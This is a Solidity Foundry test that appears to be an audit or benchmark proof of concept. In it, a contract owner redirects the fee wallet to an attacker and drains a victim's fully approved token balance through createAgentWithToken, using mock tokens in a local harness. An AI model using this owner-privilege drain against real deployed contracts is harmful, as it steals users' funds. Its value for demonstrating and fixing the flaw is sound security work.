// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9004_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = makeAddr("victim");
        address attackerWallet = makeAddr("attackerWallet");

        _victim(victim);
        _attacker(attackerWallet);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // owner enables token and sets up normal protocol config
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1000e18);

        // victim onboards normally with standing approval
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // malicious owner redirects fee wallet to attacker
        blueprint.setFeeCollectionWalletAddress(attackerWallet);

        // victim attempts normal agent creation
        vm.prank(victim);
        blueprint.createAgentWithToken(
            projectId, "proposal", dummyAddress, "https://server.crestal.network", address(mockToken)
        );

        assertEq(mockToken.balanceOf(attackerWallet), 1000e18, "attacker did not receive victim funds");
        assertEq(mockToken.balanceOf(victim), 0, "victim balance not drained");
    }
}
